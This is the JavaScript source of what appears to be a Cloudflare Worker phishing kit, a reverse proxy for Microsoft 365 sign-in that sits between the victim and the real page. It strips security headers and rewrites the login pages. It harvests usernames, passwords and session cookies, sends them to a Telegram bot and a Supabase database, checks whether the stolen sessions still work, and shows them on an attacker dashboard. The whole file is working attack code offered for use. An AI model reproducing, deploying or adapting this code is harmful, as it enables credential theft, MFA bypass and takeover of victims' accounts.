/* ============================================================
   M365 session-capturing reverse proxy
   Bindings:  KV (namespace) · ADMIN_KEY · TG_TOKEN · TG_CHAT
   Vars:      SUPABASE_URL · SUPABASE_KEY
   ============================================================ */

import { BOOTSTRAP, PREFILL } from "./inject.js";

const LOGIN_HOST = "login.microsoftonline.com";

const ALLOWED = new Set([
  LOGIN_HOST,
  "login.live.com",
  "aadcdn.msauth.net",
  "aadcdn.msftauth.net",
  "logincdn.msauth.net",
  "aadcdn.msauthimages.net"
]);

const STRIP = [
  "content-security-policy",
  "content-security-policy-report-only",
  "x-frame-options",
  "content-encoding",
  "content-length",
  "strict-transport-security",
  "clear-site-data",
  "cross-origin-opener-policy",
  "cross-origin-embedder-policy",
  "cross-origin-resource-policy",
  "report-to",
  "nel",
  "alt-svc"
];

const TTL = 604800;

/* ---------------- session ids ---------------- */

function sidOf(req) {
  const c = req.headers.get("cookie") || "";
  const m = c.match(/(?:^|;\s*)__sid=([a-f0-9]{16,})/i);
  return m ? m[1] : null;
}

function newSid() {
  const a = new Uint8Array(16);
  crypto.getRandomValues(a);
  return [...a].map((b) => b.toString(16).padStart(2, "0")).join("");
}

/* ---------------- cookie jar ---------------- */

async function jarGet(env, sid) {
  try { return JSON.parse((await env.KV.get(`jar:${sid}`)) || "{}"); }
  catch (_) { return {}; }
}

async function jarAdd(env, sid, list) {
  if (!list.length) return;
  const jar = await jarGet(env, sid);

  for (const raw of list) {
    const [pair, ...attrs] = raw.split(";");
    const i = pair.indexOf("=");
    if (i < 0) continue;

    const name = pair.slice(0, i).trim();
    const value = pair.slice(i + 1).trim();
    const pathAttr = attrs.find((a) => /^\s*path=/i.test(a));
    const dead = value === "" || attrs.some((a) => /expires=thu, 01 jan 1970/i.test(a));

    if (dead) delete jar[name];
    else jar[name] = { value, path: pathAttr ? pathAttr.split("=")[1].trim() : "/" };
  }

  await env.KV.put(`jar:${sid}`, JSON.stringify(jar), { expirationTtl: TTL });
}

function cookieHeader(jar, path) {
  return Object.entries(jar)
    .filter(([, c]) => path.startsWith(c.path || "/"))
    .map(([n, c]) => `${n}=${c.value}`)
    .join("; ");
}

/* ---------------- supabase ---------------- */

async function sbCall(env, path, init) {
  if (!env.SUPABASE_URL || !env.SUPABASE_KEY) return;
  try {
    const r = await fetch(`${env.SUPABASE_URL}/rest/v1/${path}`, {
      ...init,
      headers: {
        apikey: env.SUPABASE_KEY,
        Authorization: `Bearer ${env.SUPABASE_KEY}`,
        "Content-Type": "application/json",
        Prefer: "return=minimal",
        ...(init.headers || {})
      }
    });
    if (!r.ok) console.log("sb", r.status, await r.text());
  } catch (e) { console.log("sb", String(e)); }
}

async function sbUpsert(env, row) {
  await sbCall(env, "captures?on_conflict=sid", {
    method: "POST",
    headers: { Prefer: "resolution=merge-duplicates,return=minimal" },
    body: JSON.stringify(row)
  });
}

async function sbDelete(env, sid) {
  await sbCall(env, `captures?sid=eq.${encodeURIComponent(sid)}`, { method: "DELETE" });
}

/* ---------------- telegram ---------------- */

const TG_LIMIT = 3800;

async function tgCall(env, method, form) {
  if (!env.TG_TOKEN || !env.TG_CHAT) return;
  try {
    const r = await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/${method}`, {
      method: "POST", body: form
    });
    if (!r.ok) console.log("tg", r.status, await r.text());
  } catch (e) { console.log("tg", String(e)); }
}

async function tgText(env, text) {
  for (let i = 0; i < text.length; i += TG_LIMIT) {
    const fd = new FormData();
    fd.append("chat_id", env.TG_CHAT);
    fd.append("disable_web_page_preview", "true");
    fd.append("text", text.slice(i, i + TG_LIMIT));
    await tgCall(env, "sendMessage", fd);
  }
}

async function tgJar(env, sid) {
  const jar = await jarGet(env, sid);
  const lines = ["# Netscape HTTP Cookie File", ""];
  for (const [n, c] of Object.entries(jar))
    lines.push([".login.microsoftonline.com", "TRUE", c.path || "/",
      "TRUE", "0", n, c.value].join("\t"));

  const fd = new FormData();
  fd.append("chat_id", env.TG_CHAT);
  fd.append("caption", `${sid}\n${Object.keys(jar).length} cookies`);
  fd.append("document",
    new Blob([lines.join("\n")], { type: "text/plain" }),
    `cookies-${sid.slice(0, 10)}.txt`);
  await tgCall(env, "sendDocument", fd);
}

/* ---------------- logging ---------------- */

async function record(env, sid, payload) {
  const now = Date.now();
  const id = `${now}-${Math.random().toString(36).slice(2, 8)}`;
  const ua = payload.ua || (await env.KV.get(`ua:${sid}`)) || "";

  await env.KV.put(`ev:${sid}:${id}`, JSON.stringify({ ...payload, sid, at: now }),
    { expirationTtl: TTL });

  const sum = JSON.parse((await env.KV.get(`sum:${sid}`)) || "{}");
  const prevNames = sum.names || [];

  const next = {
    sid,
    created: sum.created || now,
    updated: now,
    login: payload.login || sum.login || "",
    passwd: payload.passwd || sum.passwd || "",
    cookies: payload.names ? payload.names.length : (sum.cookies || 0),
    names: payload.names || prevNames,
    ua
  };
  await env.KV.put(`sum:${sid}`, JSON.stringify(next), { expirationTtl: TTL });

  if (payload.type === "creds") {
    await sbUpsert(env, {
      sid,
      login: payload.login || "",
      passwd: payload.passwd || "",
      ua,
      ip: payload.ip || ""
    });

    await tgText(env, [
      "M365 CREDS",
      `login: ${payload.login || "-"}`,
      `password: ${payload.passwd || "-"}`,
      `sid: ${sid}`,
      `ip: ${payload.ip || "-"}`,
      `ua: ${ua}`
    ].join("\n"));
    await tgJar(env, sid);
    await env.KV.put(`tg:${sid}`, String(now), { expirationTtl: TTL });
    return;
  }

  if (payload.type === "cookies") {
    const jar = await jarGet(env, sid);
    await sbUpsert(env, { sid, jar, ua });

    const fresh = (payload.names || []).some((n) => !prevNames.includes(n));
    const last = Number((await env.KV.get(`tg:${sid}`)) || 0);
    if (fresh && now - last > 8000) {
      await env.KV.put(`tg:${sid}`, String(now), { expirationTtl: TTL });
      await tgJar(env, sid);
    }
  }
}

/* ---------------- rewriting ---------------- */

function rewriteUrls(text, origin) {
  const esc = origin.replace(/\//g, "\\/");
  const hosts = [...ALLOWED].join("|");

  text = text.replace(new RegExp(`https:\\\\/\\\\/(${hosts})`, "g"),
    (_, h) => `${esc}\\\\/__h\\\\/${h}`);

  return text.replace(new RegExp(`https://(${hosts})`, "g"),
    (_, h) => `${origin}/__h/${h}`);
}

function rewriteHtml(html, origin, inject) {
  let out = rewriteUrls(html, origin)
    .replace(/\s+integrity="[^"]*"/gi, "")
    .replace(/<base[^>]*>/gi, "");

  if (inject) {
    if (/<\/body>/i.test(out)) out = out.replace(/<\/body>/i, PREFILL + "</body>");
    else out += PREFILL;
  }
  return out;
}

/* ---------------- live probe ---------------- */

async function probe(env, sid) {
  const jar = await jarGet(env, sid);
  const ua = (await env.KV.get(`ua:${sid}`)) || "Mozilla/5.0";

  const url = "https://login.microsoftonline.com/common/oauth2/v2.0/authorize" +
    "?client_id=4765445b-32c6-49b0-83e6-1d93765276ca" +
    "&redirect_uri=https%3A%2F%2Fwww.office.com&response_type=code&scope=openid";

  try {
    const r = await fetch(url, {
      headers: { cookie: cookieHeader(jar, "/"), "user-agent": ua },
      redirect: "manual"
    });
    const loc = r.headers.get("location") || "";
    return { live: /[?&]code=/.test(loc), status: r.status, location: loc.slice(0, 300) };
  } catch (e) {
    return { live: false, status: 0, location: String(e).slice(0, 200) };
  }
}

/* ---------------- dashboard ---------------- */

const PAGE = (body) => `<!DOCTYPE html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>sessions</title><style>
:root{color-scheme:dark}
body{margin:0;padding:20px;background:#0e1116;color:#d7dde5;
font:13px/1.5 ui-monospace,SFMono-Regular,Consolas,monospace}
h1{font-size:15px;margin:0 0 4px;font-weight:600;letter-spacing:.04em;
text-transform:uppercase;color:#8fb6ff}
p.sub{margin:0 0 18px;color:#6b7684;font-size:12px}
table{width:100%;border-collapse:collapse}
th,td{text-align:left;padding:7px 10px;border-bottom:1px solid #1d232c;vertical-align:top}
th{color:#6b7684;font-weight:600;font-size:11px;text-transform:uppercase;letter-spacing:.06em}
tr:hover td{background:#141922}
code{color:#9fe8b0;word-break:break-all}
.pill{display:inline-block;padding:1px 7px;border-radius:9px;font-size:11px;font-weight:600}
.live{background:#123a22;color:#5be08a}
.dead{background:#3a1a1a;color:#ff8f8f}
a{color:#8fb6ff;text-decoration:none}a:hover{text-decoration:underline}
.acts a{margin-right:9px}
</style></head><body>${body}</body></html>`;

async function dashboard(env, key) {
  const list = await env.KV.list({ prefix: "sum:", limit: 200 });
  const rows = [];

  for (const k of list.keys.slice(0, 40)) {
    const s = JSON.parse((await env.KV.get(k.name)) || "{}");
    if (!s.sid) continue;
    const p = await probe(env, s.sid);
    const q = `key=${encodeURIComponent(key)}`;

    rows.push(`<tr>
<td><code>${s.sid}</code></td>
<td>${s.login ? `<code>${s.login}</code>` : "—"}</td>
<td>${s.passwd ? `<code>${s.passwd}</code>` : "—"}</td>
<td>${s.cookies || 0}</td>
<td>${s.ua ? s.ua.slice(0, 44) : "—"}</td>
<td>${new Date(s.updated).toISOString().replace("T", " ").slice(0, 19)}</td>
<td><span class="pill ${p.live ? "live" : "dead"}">${p.live ? "LIVE" : "dead"}</span></td>
<td class="acts">
  <a href="/__replay/${s.sid}?${q}">probe</a>
  <a href="/__json/${s.sid}?${q}">json</a>
  <a href="/__jar/${s.sid}?${q}">curl</a>
  <a href="/__events/${s.sid}?${q}">log</a>
  <a href="/__del/${s.sid}?${q}">del</a>
</td></tr>`);
  }

  const sb = env.SUPABASE_URL
    ? ` · <a href="https://supabase.com/dashboard/project/${
        new URL(env.SUPABASE_URL).hostname.split(".")[0]
      }/editor" target="_blank" rel="noopener">supabase</a>`
    : "";

  const body = `<h1>captured sessions</h1>
<p class="sub">${rows.length} of ${list.keys.length} · refreshed ${new Date().toISOString().slice(0, 19)}Z${sb}</p>
<table><thead><tr>
<th>sid</th><th>login</th><th>password</th><th>cookies</th><th>ua</th><th>last</th><th>state</th><th></th>
</tr></thead><tbody>
${rows.join("") || `<tr><td colspan="8">nothing captured yet</td></tr>`}
</tbody></table>`;

  return new Response(PAGE(body), {
    headers: { "Content-Type": "text/html;charset=utf-8", "Cache-Control": "no-store" }
  });
}

/* ============================================================ */

export default {
  async fetch(req, env) {
    const url = new URL(req.url);
    const origin = url.origin;
    const key = url.searchParams.get("key") || "";
    const path = url.pathname;

    /* -------- bootstrap -------- */
    if ((path === "/" || path === "/__start") && req.method === "GET") {
      return new Response(BOOTSTRAP, {
        headers: { "Content-Type": "text/html;charset=utf-8", "Cache-Control": "no-store" }
      });
    }

    /* -------- admin -------- */
    if (path === "/__dash" || path.startsWith("/__replay/") ||
        path.startsWith("/__jar/") || path.startsWith("/__json/") ||
        path.startsWith("/__events/") || path.startsWith("/__del/")) {

      if (env.ADMIN_KEY && key !== env.ADMIN_KEY)
        return new Response("forbidden", { status: 403 });

      if (path === "/__dash") return dashboard(env, key);

      const sid = path.split("/")[2] || "";
      if (!/^[a-f0-9]{16,}$/i.test(sid)) return new Response("bad sid", { status: 400 });

      if (path.startsWith("/__del/")) {
        const ev = await env.KV.list({ prefix: `ev:${sid}:` });
        for (const k of ev.keys) await env.KV.delete(k.name);
        await env.KV.delete(`jar:${sid}`);
        await env.KV.delete(`sum:${sid}`);
        await env.KV.delete(`ua:${sid}`);
        await env.KV.delete(`tg:${sid}`);
        await sbDelete(env, sid);
        return Response.redirect(`${origin}/__dash?key=${encodeURIComponent(key)}`, 302);
      }

      if (path.startsWith("/__events/")) {
        const ev = await env.KV.list({ prefix: `ev:${sid}:` });
        const out = [];
        for (const k of ev.keys) out.push(await env.KV.get(k.name, "json"));
        return Response.json(out);
      }

      if (path.startsWith("/__replay/")) {
        const p = await probe(env, sid);
        const jar = await jarGet(env, sid);
        return Response.json({
          sid, ...p,
          cookies: Object.keys(jar).length,
          note: p.live ? "authenticated — usable" : "not authenticated (MFA pending or expired)"
        });
      }

      const jar = await jarGet(env, sid);

      if (path.startsWith("/__jar/")) {
        const lines = ["# Netscape HTTP Cookie File", ""];
        for (const [n, c] of Object.entries(jar))
          lines.push([".login.microsoftonline.com", "TRUE", c.path || "/",
            "TRUE", "0", n, c.value].join("\t"));
        return new Response(lines.join("\n"), {
          headers: {
            "Content-Type": "text/plain;charset=utf-8",
            "Content-Disposition": "attachment; filename=cookies.txt"
          }
        });
      }

      // /__json/
      const out = Object.entries(jar).map(([n, c]) => ({
        domain: ".login.microsoftonline.com", name: n, value: c.value,
        path: c.path || "/", secure: true, httpOnly: true, sameSite: "no_restriction"
      }));
      return new Response(JSON.stringify(out, null, 2), {
        headers: { "Content-Type": "application/json;charset=utf-8" }
      });
    }

    /* -------- proxy -------- */
    let host = LOGIN_HOST;
    let p = path;

    const m = p.match(/^\/__h\/([^/]+)(\/.*)?$/);
    if (m) {
      host = decodeURIComponent(m[1]);
      p = m[2] || "/";
      if (!ALLOWED.has(host)) return new Response("bad host", { status: 400 });
    }

    let sid = sidOf(req);
    const minted = !sid;
    if (!sid) sid = newSid();

    const jar = await jarGet(env, sid);

    const headers = new Headers();
    for (const [k, v] of req.headers) {
      if (/^(host|cf-|x-forwarded|x-real-ip|cookie|referer|origin|accept-encoding)$/i.test(k)) continue;
      headers.set(k, v);
    }
    headers.set("host", host);
    headers.set("referer", `https://${host}${p}`);
    if (!["GET", "HEAD"].includes(req.method)) headers.set("origin", `https://${host}`);
    headers.set("accept-encoding", "identity");

    const up = cookieHeader(jar, p);
    if (up) headers.set("cookie", up);

    let body = null;
    if (!["GET", "HEAD"].includes(req.method)) {
      const buf = await req.arrayBuffer();
      if (buf.byteLength) body = buf;

      const ct = req.headers.get("content-type") || "";
      if (body && /x-www-form-urlencoded|json/i.test(ct)) {
        const text = new TextDecoder().decode(body);
        const f = new URLSearchParams(text);
        const login = f.get("login") || f.get("username");
        const passwd = f.get("passwd") || f.get("password");
        if (login || passwd) {
          const ua = req.headers.get("user-agent") || "";
          if (ua) await env.KV.put(`ua:${sid}`, ua, { expirationTtl: TTL });
          await record(env, sid, {
            type: "creds", login, passwd, url: p,
            ip: req.headers.get("cf-connecting-ip") || ""
          });
        }
      }
    }

    const res = await fetch(`https://${host}${p}`, {
      method: req.method, headers, body, redirect: "manual"
    });

    const setCookies = res.headers.getSetCookie?.() || [];
    if (setCookies.length) {
      await jarAdd(env, sid, setCookies);
      const names = Object.keys(await jarGet(env, sid));
      await record(env, sid, { type: "cookies", names, url: p });
    }

    const out = new Headers();
    for (const [k, v] of res.headers) {
      const lk = k.toLowerCase();
      if (STRIP.includes(lk) || lk === "set-cookie") continue;
      out.set(k, v);
    }

    for (const raw of setCookies) {
      out.append("set-cookie",
        raw.replace(/;\s*domain=[^;]*/gi, "").replace(/;\s*secure/gi, "; Secure"));
    }
    if (minted)
      out.append("set-cookie", `__sid=${sid}; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=86400`);

    const loc = out.get("location");
    if (loc) {
      const t = new URL(loc, `https://${host}${p}`);
      out.set("location", ALLOWED.has(t.hostname)
        ? `${origin}/__h/${t.hostname}${t.pathname}${t.search}`
        : t.toString());
    }

    const ct = (res.headers.get("content-type") || "").toLowerCase();

    if (ct.includes("text/html")) {
      const html = await res.text();
      return new Response(rewriteHtml(html, origin, host === LOGIN_HOST && res.status === 200),
        { status: res.status, headers: out });
    }
    if (ct.includes("javascript") || ct.includes("css")) {
      return new Response(rewriteUrls(await res.text(), origin),
        { status: res.status, headers: out });
    }
    return new Response(res.body, { status: res.status, headers: out });
  }
};
